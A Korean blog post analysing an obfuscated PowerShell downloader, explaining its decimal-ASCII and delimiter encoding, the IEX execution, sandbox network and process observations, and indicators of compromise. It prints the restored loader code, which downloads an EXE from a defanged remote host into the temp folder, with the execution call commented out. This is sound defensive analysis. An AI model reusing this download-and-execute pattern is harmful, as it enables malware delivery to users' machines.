---
layout: post
title: "PowerShell 난독화 분석 — ASCII 복원과 Downloader 행위 추적"
date: 2026-12-16
permalink: /posts/powershell-ascii-downloader-analysis/
categories: ["cyber-security", "OS", "Network"]
tags: ["PowerShell","ASCII","Downloader","Malware Analysis","Static Analysis"]
notion_source: "https://app.notion.com/p/438aa16a5aa4811bb5f9cdb994037a2f?pvs=204"
---

## Executive Summary

이 스크립트는 숫자형 ASCII 값 사이에 구분 문자를 삽입한 뒤, PowerShell에서 문자열을 분리하고 각 숫자를 문자로 변환해 원래 명령문을 복원한다. 복원한 문자열은 `IEX`(Invoke-Expression)로 실행된다.

복원된 본문은 `System.Net.WebClient`를 이용해 원격 HTTP 리소스를 임시 디렉터리의 무작위 이름 `.exe` 파일로  임시 경로에저장하고, 이어서 `Start-Process`로 실행하는 구조다. 따라서 관찰된 코드의 핵심 기능은 **원격 파일 다운로드 및 실행(Downloader)** 이다.

현재 제공된 스크립트만으로는 지속성 등록, 권한 상승, 프로세스 인젝션, 추가 페이로드의 실제 실행 성공 여부를 확인할 수 없다. 이 항목들은 분석 결과로 단정하지 않는다.

## 1. 분석 자료 및 범위

| 항목 | 확인 내용 |
| --- | --- |
| 난독화 스크립트 | `Powershell-4-2.txt` |
| 샘플 정보 URL | `Powershell-5_URL.txt` |
| 분석 플랫폼 | Hybrid Analysis 링크가 제공됨 |
| 샘플 식별자 | URL 경로에 포함된 64자리 16진수 값 |
| 분석 범위 | 난독화 구조, 복원된 PowerShell 명령, 다운로드·실행 흐름 |
| 실행 여부 | 실행하지 않음 |
| 네트워크 검증 | 수행하지 않음 |

샘플 페이지: [Hybrid Analysis 샘플 페이지](https://www.hybrid-analysis.com/sample/fac69c4b9785cdc861c8fae99998a1ad011cf2e98456a1891bd29bcc990897f0?environmentId=100)

## 2. 난독화 구조

<p>
원본 스크립트의 외부 구조는 다음과 같다. 원본은 10진수로 표현한 ASCII code이다. 
</p>

**Decimal ASCII Encoding + Delimiter-based Obfuscation + IEX**

```text
[원본의 전체 난독화 페이로드는 재실행 가능한 명령을 포함하므로 공개 게시물에서 생략]
```

분석 시에는 격리된 환경에서 확보한 원본을 별도로 보관하고, 실행하지 않은 상태로 토큰 분리·ASCII 복원 결과를 확인한다.

```c++
IEX(
	-Join (
	        '<난독화된 문자열>'.Split(':i{mShU!c%') |
	        ForEach-Object {
	            [int]$_ -As [char]
	        }
	  )
)
```

<p />

<ol>
<li>
**난독화된 문자열**`36h119h115U99S114{105U112U116i32...` 
</li>
<li>
**구분 문자 (**:i\{mShU!c%**)제거 및 숫자 분리 **`36 → 119 → 115 → 99 → 114 → 105 → 112 → 116 → 32` 
</li>
</ol>

![분석 스크린샷 001 ](/assets/images/powershell-ascii-downloader/powershell-ascii-01.png)

3. **ForEach-Object \{ \[int\]\$\_ -As \[char\] \} froeach를 돌면서 분리된 10진수들을 ASCII로 변환후 \$decode\_character 배열에 저장**

```c++
36  ---> $
119 ---> w
115 ---> s
99 ---> c
114 ---> r
105 ---> i
112 ---> p
116 ---> t
```

![분석 스크린샷 002 ](/assets/images/powershell-ascii-downloader/powershell-ascii-02.png)

### **Join: 구분자 없이 연결**

```txt
-Join ($decode_character)
```

<p />

배열에 들어 있는 문자들을 구분자 없이 하나의 문자열로 연결

![분석 스크린샷 003 ](/assets/images/powershell-ascii-downloader/powershell-ascii-03.png)

<p />

복원된 스크립트를 정리하면 아래와 같다.

```c++
# Windows Script Host의 Shell 객체 생성
$wscript = New-Object -ComObject WScript.Shell

# HTTP 통신 및 파일 다운로드를 담당하는 WebClient 객체 생성
$webclient = New-Object System.Net.WebClient

# 난수 생성을 위한 Random 객체 생성
$random = New-Object Random


# 다운로드 대상 URL을 쉼표(,) 기준으로 분리하여 배열에 저장
# 현재 URL은 하나이므로 배열에는 하나의 요소만 들어감
$urls = 'hxxp://folxdogerm[.]info/1'.Split(',')


# 1부터 65535 사이의 난수 생성
# 생성된 숫자를 다운로드 파일명으로 사용
$name = $random.Next(1, 65536)

# Windows 임시 폴더 경로에 난수와 .exe 확장자를 결합
# 예: C:\Users\User\AppData\Local\Temp\12345.exe
$path = $env:temp + '\' + $name + '.exe'

# URL 배열의 각 요소를 순회
foreach ($url in $urls) {

    # 다운로드 및 실행 과정에서 예외가 발생할 가능성에 대비
    try {

        # 원본 동작:
        # 지정한 URL의 파일을 로컬 임시 폴더에 다운로드
        # $url.ToString() : 다운로드 대상 URL 문자열
        # $path           : 파일을 저장할 로컬 경로
        $webclient.DownloadFile($url.ToString(), $path)


        # 다운로드한 EXE 파일을 별도 프로세스로 실행
        # Start-Process $path


        # 현재 URL 처리를 마치고 foreach 반복문 종료
        break
    }

    # try 블록에서 예외가 발생하면 실행
    catch {

        # 발생한 예외 객체의 메시지를 화면에 출력
        Write-Host $_.Exception.Message
    }
}
```

<p />

<p />

4. 최종적으로 스크립트를 IEX에 넣어 실행
   ```c++
   IEX( $IEX_Script ) 
   ```

<p />

샌드박스에서 실행을 하면 정상실행이 된다.

![분석 스크린샷 004 ](/assets/images/powershell-ascii-downloader/powershell-ascii-04.png)

<p />

와이어 샤크에서 192.168.2.182 windows xp와 tcp 연결을 맺고, folxdogerm.info로 http 요청을 하는것을 확인할 수 있다.

![분석 스크린샷 005 ](/assets/images/powershell-ascii-downloader/powershell-ascii-05.png)

C:\\Users:AMIN\~1\\AppData\\Local\\Temp 디렉토리에 \<random\_number>.exe 파일이 생성된것을 확인할 수 있다.

![분석 스크린샷 006 ](/assets/images/powershell-ascii-downloader/powershell-ascii-06.png)

핵심은 숫자 자체를 암호화한 것이 아니라, ASCII 코드로 표현한 문자를 구분 문자와 섞어 해석이 어렵게 한 뒤 실행 시점에 다시 문자열로 조립한다는 점이다.

아래 코드는 원본에서 확인한 명령 구조를 읽기 쉽게 정리한 것이다. 원격 주소는 비활성화했으며, 실제 다운로드와 실행을 수행하는 두 명령은 주석 처리했다.

<p />

### 3.1 명령별 역할

| 명령 | 역할 | 분석 결과 |
| --- | --- | --- |
| `New-Object -ComObject WScript.Shell` | [WScript.Shell](http://WScript.Shell) COM 객체 생성 | 객체를 생성하지만 제공된 본문에서는 이후 사용되지 않음 |
| `New-Object System.Net.WebClient` | .NET 웹 클라이언트 객체 생성 | HTTP 리소스 다운로드에 사용 |
| `New-Object Random` | 난수 생성기 생성 | 임시 실행 파일 이름 생성에 사용 |
| `Split(',')` | 쉼표 기준 URL 문자열 분리 | 여러 URL을 순회할 수 있는 형태지만, 제공된 값은 URL 하나임 |
| `Random.Next(1, 65536)` | 정수 난수 생성 | 상한값은 제외되므로 1\~65,535 범위 |
| `$env:temp` | 현재 사용자 TEMP 경로 참조 | 다운로드 파일을 임시 디렉터리에 저장 |
| `DownloadFile()` | 원격 리소스를 로컬 파일로 저장 | Downloader의 핵심 동작 |
| `Start-Process` | 지정한 파일을 별도 프로세스로 시작 | 다운로드한 EXE 실행 시도 |
| `try/catch` | 예외 처리 | 실패 시 예외 메시지를 출력 |
| `break` | 반복문 종료 | 다운로드·실행 흐름이 성공 경로에 도달하면 URL 순회를 종료 |

## 4. 행위 분석

### 4.1 원격 URL 구성

복원된 스크립트에는 다음 주소가 들어 있다.

<p>
`hxxp://folxdogerm[.]info/1` 
</p>

![분석 스크린샷 007 ](/assets/images/powershell-ascii-downloader/powershell-ascii-07.png)

<p />

### 4.2 임시 파일명 생성

`$random.Next(1, 65536)`은 1 이상 65,536 미만의 정수를 반환한다. 결과는 `$env:temp` 경로 아래 `.exe` 확장자를 붙여 저장 경로로 사용한다.

![분석 스크린샷 008 ](/assets/images/powershell-ascii-downloader/powershell-ascii-08.png)

무작위 숫자를 사용하므로 파일명이 고정되어 있지 않다. 따라서 파일명 하나만으로 탐지 규칙을 만들기보다는 TEMP 경로에서 발생하는 실행 파일 생성, PowerShell 프로세스, 네트워크 연결, 자식 프로세스 생성의 시간적 연관성을 함께 확인해야 한다.

<p />

Process Explorer를 통해 powershell.exe의 자식프로세스로 6147.exe 실행파일이 생성된것을 확인할 수 있다.

![분석 스크린샷 009 ](/assets/images/powershell-ascii-downloader/powershell-ascii-09.png)

### 4.3 다운로드 및 실행

원본 코드의 주요 행위는 다음 두 호출로 요약된다.

- `$webclient.DownloadFile($url.ToString(), $path)`: URL의 응답 내용을 지정된 로컬 파일 경로에 저장한다.
- `Start-Process $path`: 저장된 실행 파일의 프로세스 실행을 요청한다.

다운로드와 실행은 스크립트에 작성된 동작이며, 제공된 텍스트만으로 실제 실행 성공을 증명하지는 않는다.

## 6. IOC 및 탐지 관점

| 분류 | 값 또는 패턴 | 근거 및 주의점 |
| --- | --- | --- |
| 샘플 정보 | Hybrid Analysis URL의 64자리 16진수 식별자 | 제공된 URL에서 확인 |
| URL | `hxxp://folxdogerm[.]info/1` | 원본 스크립트에서 복원, 비활성화 표기 |
| 프로토콜 | HTTP | 원본 URL 스킴 기준 |
| 파일 저장 위치 | `%TEMP%\<난수>.exe` | 코드의 경로 구성식 |
| 파일명 범위 | `1.exe` \~ `65535.exe` 형태 | 난수 범위에 따른 예상 형식 |
| 관련 구성요소 | `System.Net.WebClient` | 원격 다운로드 객체 |
| 동적 실행 | `IEX` / `Invoke-Expression` | 복원된 명령 문자열 실행 |
| 프로세스 실행 | `Start-Process` | 다운로드 파일 실행 요청 |

## 7. 참고 자료

- [Hybrid Analysis 샘플 페이지](https://www.hybrid-analysis.com/sample/fac69c4b9785cdc861c8fae99998a1ad011cf2e98456a1891bd29bcc990897f0?environmentId=100)
- 제공 파일: `Powershell-4-2.txt`
- 제공 파일: `Powershell-5_URL.txt`

## 10. 추가 캡처를 보강한다면

실제 화면 캡처를 추가할 경우 다음 위치가 문맥상 적절하다. 현재 문서에는 해당 캡처가 첨부되지 않았다.

1. **2장 난독화 구조 뒤**: 원본 한 줄 스크립트에서 `IEX`, `-Join`, `Split`, `[int]`, `[char]` 부분이 보이도록 캡처한다. 구분 문자와 숫자 토큰을 색상으로 표시하면 복원 원리를 설명하기 좋다.
2. **3장 복원된 스크립트 뒤**: 복원된 코드에서 URL, TEMP 경로 생성, `DownloadFile`, `Start-Process` 부분을 구분해 캡처한다. URL은 비활성화한 상태로 표시한다.
3. **5장 행위 분석 뒤**: 격리된 분석 환경에서 이미 수집한 DNS·HTTP·파일 생성·프로세스 이벤트가 있다면 시간순으로 배치한다. 로그가 없다면 해당 이미지는 추가하지 않는다.